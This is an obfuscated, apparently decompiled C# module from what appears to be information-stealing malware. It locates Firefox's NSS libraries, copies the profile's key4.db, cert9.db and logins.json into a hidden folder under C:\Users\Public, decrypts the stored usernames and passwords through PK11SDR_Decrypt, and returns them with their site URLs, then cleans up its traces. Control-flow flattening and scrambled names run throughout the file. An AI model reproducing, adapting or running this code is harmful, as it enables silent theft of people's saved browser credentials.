using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using c.Json;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace NoName;

public static class NSSHelper
{
	public struct TSECItem
	{
		public int type;

		public IntPtr data;

		public int len;
	}

	private static IntPtr C7CQbxnEv;

	private static IntPtr S4CA8gleC;

	private static NSSHelper nqkuAxGombRW8lg8dVB;

	[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]
	public static extern int NSS_Init(string configdir);

	[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]
	public static extern int PK11SDR_Decrypt(ref TSECItem data, ref TSECItem result, int cx);

	[DllImport("nss3.dll", CallingConvention = CallingConvention.Cdecl)]
	public static extern int NSS_Shutdown();

	[DllImport("kernel32.dll", CharSet = CharSet.Auto, EntryPoint = "LoadLibrary", SetLastError = true)]
	private static extern IntPtr I0f58Ul0H(string P_0);

	[DllImport("kernel32.dll", EntryPoint = "FreeLibrary", SetLastError = true)]
	[return: MarshalAs(UnmanagedType.Bool)]
	private static extern bool Lo5mheo2g(IntPtr P_0);

	private static bool hRGgM2reL(string P_0)
	{
		int num = 4;
		int num3 = default(int);
		string[] array2 = default(string[]);
		string text2 = default(string);
		int num4 = default(int);
		string[] array4 = default(string[]);
		bool flag = default(bool);
		string text3 = default(string);
		IntPtr intPtr = default(IntPtr);
		string value = default(string);
		string text4 = default(string);
		string[] array5 = default(string[]);
		string text5 = default(string);
		string[] array = default(string[]);
		string[] array3 = default(string[]);
		string text = default(string);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				switch (num2)
				{
				case 1:
					if (num3 < array2.Length)
					{
						goto case 29;
					}
					goto IL_04f4;
				case 11:
					text2 = null;
					num2 = 30;
					continue;
				case 20:
					if (num4 < array4.Length)
					{
						goto end_IL_0012;
					}
					break;
				case 16:
					if (flag)
					{
						goto case 14;
					}
					goto case 27;
				case 17:
					if (text3 == "nss3.dll")
					{
						C7CQbxnEv = intPtr;
						num2 = 16;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d141720b702640f2ae2fd074ceaf7beb != 0)
						{
							num2 = 0;
						}
						continue;
					}
					goto case 16;
				case 19:
					Environment.SetEnvironmentVariable("PATH", value);
					num2 = 8;
					continue;
				case 10:
					flag = false;
					num2 = 25;
					continue;
				case 22:
					intPtr = I0f58Ul0H(text2);
					if (intPtr != IntPtr.Zero)
					{
						num2 = 13;
						continue;
					}
					goto case 2;
				default:
					if (!x0Eof2GWC6TpUdgRFmf(I0f58Ul0H(text4), IntPtr.Zero))
					{
						num2 = 5;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_130a4f42769b4159bdfd1df4f42ff1bc == 0)
						{
							num2 = 7;
						}
						continue;
					}
					goto IL_04f4;
				case 21:
				case 23:
					text3 = array4[num4];
					num2 = 11;
					continue;
				case 4:
					array5 = new string[2] { "mozglue.dll", "nss3.dll" };
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b == 0)
					{
						num2 = 1;
					}
					continue;
				case 8:
					return flag;
				case 5:
					if (num3 < array2.Length)
					{
						text2 = (string)MCZpFVGVZUGOyj1ot5B(array2[num3], text3);
						if (oRRJjBGe3MS6qvjXBdk(text2))
						{
							num2 = 7;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f557cbc46a0148bd9dea12ef9363f841 == 0)
							{
								num2 = 22;
							}
							continue;
						}
						goto case 25;
					}
					goto case 16;
				case 18:
					if (!oRRJjBGe3MS6qvjXBdk(text4))
					{
						num2 = 12;
						continue;
					}
					goto default;
				case 2:
					Marshal.GetLastWin32Error();
					num2 = 10;
					continue;
				case 9:
					goto end_IL_0012;
				case 13:
					if (lQhskBGwNnJcyVDXslt(text3, "mozglue.dll"))
					{
						S4CA8gleC = intPtr;
						num2 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a != 0)
						{
							num2 = 17;
						}
						continue;
					}
					goto case 17;
				case 26:
				case 28:
					if (num4 < array4.Length)
					{
						num2 = 21;
						continue;
					}
					goto case 27;
				case 14:
					num4++;
					num2 = 28;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a == 0)
					{
						num2 = 14;
					}
					continue;
				case 7:
					Marshal.GetLastWin32Error();
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_93767795ab8c4dca9bcf8000910a7fcd != 0)
					{
						num2 = 6;
					}
					continue;
				case 29:
					text4 = (string)MCZpFVGVZUGOyj1ot5B(array2[num3], text5);
					num2 = 18;
					continue;
				case 25:
					num3++;
					num2 = 5;
					continue;
				case 6:
				case 12:
					num3++;
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3ba32fa5648b4e8f8fa07f09753cd914 != 0)
					{
						num2 = 1;
					}
					continue;
				case 30:
					array2 = array;
					num3 = 0;
					goto case 5;
				case 3:
				{
					array3 = new string[5] { "plds4.dll", "plc4.dll", "nssutil3.dll", "ssl3.dll", "smime3.dll" };
					string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
					string folderPath2 = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
					array = new string[11]
					{
						P_0,
						AppDomain.CurrentDomain.BaseDirectory,
						"C:\\Program Files (x86)\\Mozilla Firefox",
						"C:\\Program Files\\Mozilla Firefox",
						(string)pl0rmNGPfOwgE7XyMWn(Environment.SpecialFolder.System),
						Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "drivers"),
						Environment.GetFolderPath(Environment.SpecialFolder.Windows),
						(string)MCZpFVGVZUGOyj1ot5B(folderPath, "Mozilla Firefox"),
						Path.Combine(folderPath, "Mozilla"),
						Path.Combine(folderPath2, "Mozilla\\Firefox"),
						"C:\\ProgramData\\Mozilla"
					};
					flag = true;
					array4 = array5;
					num4 = 0;
					num2 = 26;
					continue;
				}
				case 15:
					array2 = array;
					num3 = 0;
					goto case 1;
				case 24:
					value = (string)j6svl7GEZNbaA4Nt2ZN(Icmk2fGdIdVZ7GIdJmI(";", array), ";", text);
					num2 = 19;
					continue;
				case 27:
					{
						if (flag)
						{
							array4 = array3;
							num4 = 0;
							num2 = 20;
							continue;
						}
						break;
					}
					IL_04f4:
					num4++;
					goto case 20;
				}
				text = (string)(Ky3C0fGDf2un40ijVOw("PATH") ?? string.Empty);
				num2 = 15;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a87654cc340049c4956efba28ed423ae != 0)
				{
					num2 = 24;
				}
				continue;
				end_IL_0012:
				break;
			}
			text5 = array4[num4];
			text4 = null;
			num = 15;
		}
	}

	private static void kDcT6u6AS()
	{
		try
		{
			int num;
			if (x0Eof2GWC6TpUdgRFmf(C7CQbxnEv, IntPtr.Zero))
			{
				num = 3;
				goto IL_0029;
			}
			goto IL_008b;
			IL_0052:
			Lo5mheo2g(S4CA8gleC);
			num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_34d354a804a24a42981c3147e005d506 == 0)
			{
				num = 0;
			}
			goto IL_0029;
			IL_0029:
			while (true)
			{
				switch (num)
				{
				default:
					S4CA8gleC = IntPtr.Zero;
					return;
				case 2:
					break;
				case 1:
					goto IL_007c;
				case 3:
					NSS_Shutdown();
					Lo5mheo2g(C7CQbxnEv);
					num = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_130a4f42769b4159bdfd1df4f42ff1bc == 0)
					{
						num = 1;
					}
					continue;
				}
				break;
			}
			goto IL_0052;
			IL_007c:
			C7CQbxnEv = IntPtr.Zero;
			goto IL_008b;
			IL_008b:
			if (!(S4CA8gleC != IntPtr.Zero))
			{
				return;
			}
			goto IL_0052;
		}
		catch (Exception)
		{
		}
	}

	private static string qdgIlEmSN(string P_0)
	{
		string text = (string)q1snFyGCxv72J91HqBi(new DirectoryInfo(P_0));
		string text2 = Path.Combine("C:\\Users\\Public", (string)j6svl7GEZNbaA4Nt2ZN(text, "_", Guid.NewGuid().ToString()));
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d82f76cc7f65446ba4ea176f812ac2c5 != 0)
		{
			num = 0;
		}
		int num2 = default(int);
		string[] array = default(string[]);
		string text3 = default(string);
		string path = default(string);
		string destFileName = default(string);
		while (true)
		{
			switch (num)
			{
			case 4:
				if (num2 < array.Length)
				{
					goto case 5;
				}
				return text2;
			case 1:
				text3 = Path.Combine(P_0, path);
				num = 2;
				break;
			case 6:
				if (File.Exists(text3))
				{
					try
					{
						File.Copy(text3, destFileName, overwrite: true);
					}
					catch (Exception)
					{
					}
				}
				num2++;
				goto case 4;
			default:
				Directory.CreateDirectory(text2);
				num = 3;
				break;
			case 2:
				destFileName = Path.Combine(text2, path);
				num = 6;
				break;
			case 5:
				path = array[num2];
				num = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b8f757b1bb0e439590d062ef1dfd1ea8 != 0)
				{
					num = 1;
				}
				break;
			case 3:
			{
				array = new string[3] { "key4.db", "cert9.db", "logins.json" };
				num2 = 0;
				int num3 = 4;
				num = num3;
				break;
			}
			}
		}
	}

	public static bool Initialize(string firefoxPath, string profilePath)
	{
		bool result = default(bool);
		try
		{
			string text = Path.Combine(profilePath, "key4.db");
			int num = 10;
			string text2 = default(string);
			string configdir = default(string);
			string path = default(string);
			while (true)
			{
				int num2;
				switch (num)
				{
				case 7:
					result = false;
					num = 3;
					continue;
				case 10:
					text2 = (string)MCZpFVGVZUGOyj1ot5B(profilePath, "cert9.db");
					num2 = 2;
					goto IL_0018;
				case 8:
					break;
				case 5:
					break;
				case 12:
					break;
				case 3:
					break;
				case 9:
					if (NSS_Init(configdir) != 0)
					{
						try
						{
							if (NSS_Init(profilePath) == 0)
							{
								int num3 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0bc8b267bfa54292a9e9e8a4dbf325d8 != 0)
								{
									num3 = 0;
								}
								result = num3 switch
								{
									_ => true, 
								};
								break;
							}
						}
						catch (Exception)
						{
						}
						result = false;
						num = 5;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_22734a47d83541139171e7dc76c8ba33 == 0)
						{
							num = 4;
						}
						continue;
					}
					result = true;
					break;
				case 11:
					configdir = (string)BeR82lGyojGZv3CAovZ(profilePath);
					try
					{
						if (NSS_Init(configdir) == 0)
						{
							result = true;
							break;
						}
					}
					catch (Exception)
					{
					}
					if (!nkZLcJGxVIlos6J0OZD(firefoxPath))
					{
						num2 = 4;
						goto IL_0018;
					}
					goto case 9;
				case 1:
					result = false;
					num = 10;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b != 0)
					{
						num = 12;
					}
					continue;
				case 2:
					path = (string)MCZpFVGVZUGOyj1ot5B(profilePath, "logins.json");
					if (!oRRJjBGe3MS6qvjXBdk(text))
					{
						result = false;
						num = 8;
						continue;
					}
					if (!File.Exists(text2))
					{
						result = false;
						num = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 != 0)
						{
							num = 0;
						}
						continue;
					}
					goto case 6;
				case 4:
					try
					{
						if (NSS_Init(profilePath) == 0)
						{
							result = true;
							break;
						}
					}
					catch (Exception)
					{
					}
					goto case 1;
				case 0:
					break;
				case 6:
					{
						if (File.Exists(path))
						{
							new FileInfo(text);
							new FileInfo(text2);
							num = 11;
							continue;
						}
						num2 = 7;
						goto IL_0018;
					}
					IL_0018:
					num = num2;
					continue;
				}
				break;
			}
		}
		catch (Exception)
		{
			int num4 = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_833ce51a6cb04c33bf143f6377223088 != 0)
			{
				num4 = 0;
			}
			result = num4 switch
			{
				_ => false, 
			};
		}
		return result;
	}

	public static string DecryptData(string encryptedData)
	{
		if (!o8TkHIGhsYfSqC2SAfl(encryptedData))
		{
			IntPtr intPtr = IntPtr.Zero;
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd == 0)
			{
				num = 0;
			}
			switch (num)
			{
			case 1:
				break;
			default:
			{
				string result2 = default(string);
				try
				{
					byte[] array = Convert.FromBase64String(encryptedData);
					int num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9a4588a8474743498d0eb0c44757fd4e != 0)
					{
						num2 = 0;
					}
					byte[] array2 = default(byte[]);
					TSECItem result = default(TSECItem);
					TSECItem tSECItem = default(TSECItem);
					TSECItem data = default(TSECItem);
					while (true)
					{
						switch (num2)
						{
						case 8:
							result2 = null;
							break;
						case 7:
							result2 = ((Encoding)jQpyXhGbb1yaIWcALRv()).GetString(array2);
							num2 = 3;
							continue;
						case 3:
							break;
						case 9:
							Marshal.Copy(result.data, array2, 0, result.len);
							num2 = 7;
							continue;
						case 1:
							tSECItem = default(TSECItem);
							num2 = 1;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_eb3a15d58c584d2b94de1658e296d4b2 == 0)
							{
								num2 = 4;
							}
							continue;
						case 2:
							data = tSECItem;
							num2 = 6;
							continue;
						case 5:
							if (result.len > 0)
							{
								array2 = new byte[result.len];
								num2 = 9;
								continue;
							}
							goto case 8;
						case 4:
							tSECItem.data = Li2pRFGFEK478ADABdg(array.Length);
							tSECItem.len = array.Length;
							num2 = 2;
							continue;
						default:
							if (PK11SDR_Decrypt(ref data, ref result, 0) == 0)
							{
								num2 = 5;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 == 0)
								{
									num2 = 5;
								}
								continue;
							}
							goto case 8;
						case 6:
							intPtr = data.data;
							Marshal.Copy(array, 0, data.data, array.Length);
							tSECItem = new TSECItem
							{
								data = IntPtr.Zero,
								len = 0
							};
							result = tSECItem;
							num2 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_30d8c1d21c794d2693cb2ba9727b7142 != 0)
							{
								num2 = 0;
							}
							continue;
						}
						break;
					}
				}
				catch (Exception)
				{
					result2 = null;
					int num3 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8b27bc03e93945f9afbdd4d2b3e1912e != 0)
					{
						num3 = 0;
					}
					switch (num3)
					{
					case 0:
						break;
					}
				}
				finally
				{
					if (!x0Eof2GWC6TpUdgRFmf(intPtr, IntPtr.Zero))
					{
						int num4 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_7bbd988598524750a3ec0c2b83687b12 != 0)
						{
							num4 = 0;
						}
						switch (num4)
						{
						case 0:
							break;
						}
					}
					else
					{
						fD0Mc9GceMkFbqLJAuY(intPtr);
					}
				}
				return result2;
			}
			}
		}
		return null;
	}

	public static List<PasswordEntry> GetFirefoxPasswords(string loginsPath, string firefoxPath, string profilePath)
	{
		List<PasswordEntry> list = new List<PasswordEntry>();
		string text = null;
		if (!File.Exists(loginsPath))
		{
			return list;
		}
		try
		{
			string text2 = File.ReadAllText(loginsPath);
			File.WriteAllText("logins.json", text2);
			List<FirefoxJsonParser.FirefoxLoginEntry> list2 = FirefoxJsonParser.ParseLogins(text2);
			if (list2.Count == 0)
			{
				return list;
			}
			if (!Initialize(firefoxPath, profilePath))
			{
				return list;
			}
			text = Path.Combine("C:\\Users\\Public", new DirectoryInfo(profilePath).Name + "_" + Guid.NewGuid());
			foreach (FirefoxJsonParser.FirefoxLoginEntry item in list2)
			{
				try
				{
					string hostname = item.Hostname;
					string encryptedUsername = item.EncryptedUsername;
					string encryptedPassword = item.EncryptedPassword;
					if (!string.IsNullOrEmpty(encryptedUsername) && !string.IsNullOrEmpty(encryptedPassword))
					{
						string text3 = DecryptData(encryptedUsername);
						string text4 = DecryptData(encryptedPassword);
						if (text3 != null && text4 != null)
						{
							list.Add(new PasswordEntry
							{
								Url = hostname,
								Username = text3,
								Password = text4
							});
						}
					}
				}
				catch (Exception)
				{
				}
			}
		}
		catch (Exception)
		{
		}
		finally
		{
			kDcT6u6AS();
			if (text != null && Directory.Exists(text))
			{
				try
				{
					Directory.Delete(text, recursive: true);
				}
				catch (Exception)
				{
				}
			}
		}
		return list;
	}

	static NSSHelper()
	{
		int num = 2;
		int num2 = num;
		while (true)
		{
			switch (num2)
			{
			case 2:
				jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9ba120a1cd824217a1d28ab782973e99 == 0)
				{
					num2 = 1;
				}
				break;
			default:
				S4CA8gleC = IntPtr.Zero;
				return;
			case 1:
				XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
				C7CQbxnEv = IntPtr.Zero;
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d == 0)
				{
					num2 = 0;
				}
				break;
			}
		}
	}

	internal static object pl0rmNGPfOwgE7XyMWn(Environment.SpecialFolder P_0)
	{
		return Environment.GetFolderPath(P_0);
	}

	internal static object MCZpFVGVZUGOyj1ot5B(object P_0, object P_1)
	{
		return Path.Combine((string)P_0, (string)P_1);
	}

	internal static bool oRRJjBGe3MS6qvjXBdk(object P_0)
	{
		return File.Exists((string?)P_0);
	}

	internal static bool lQhskBGwNnJcyVDXslt(object P_0, object P_1)
	{
		return (string?)P_0 == (string?)P_1;
	}

	internal static bool x0Eof2GWC6TpUdgRFmf(IntPtr P_0, IntPtr P_1)
	{
		return P_0 != P_1;
	}

	internal static object Ky3C0fGDf2un40ijVOw(object P_0)
	{
		return Environment.GetEnvironmentVariable((string)P_0);
	}

	internal static object Icmk2fGdIdVZ7GIdJmI(object P_0, object P_1)
	{
		return string.Join((string?)P_0, (string?[])P_1);
	}

	internal static object j6svl7GEZNbaA4Nt2ZN(object P_0, object P_1, object P_2)
	{
		return (string?)P_0 + (string?)P_1 + (string?)P_2;
	}

	internal static bool mYDZ3EGqMjmNp3DJwRg()
	{
		return nqkuAxGombRW8lg8dVB == null;
	}

	internal static NSSHelper KcHNGwGk2jPZfWvIxto()
	{
		return nqkuAxGombRW8lg8dVB;
	}

	internal static object q1snFyGCxv72J91HqBi(object P_0)
	{
		return ((FileSystemInfo)P_0).Name;
	}

	internal static object BeR82lGyojGZv3CAovZ(object P_0)
	{
		return qdgIlEmSN((string)P_0);
	}

	internal static bool nkZLcJGxVIlos6J0OZD(object P_0)
	{
		return hRGgM2reL((string)P_0);
	}

	internal static bool o8TkHIGhsYfSqC2SAfl(object P_0)
	{
		return string.IsNullOrEmpty((string?)P_0);
	}

	internal static IntPtr Li2pRFGFEK478ADABdg(int P_0)
	{
		return Marshal.AllocHGlobal(P_0);
	}

	internal static object jQpyXhGbb1yaIWcALRv()
	{
		return Encoding.UTF8;
	}

	internal static void fD0Mc9GceMkFbqLJAuY(IntPtr P_0)
	{
		Marshal.FreeHGlobal(P_0);
	}
}
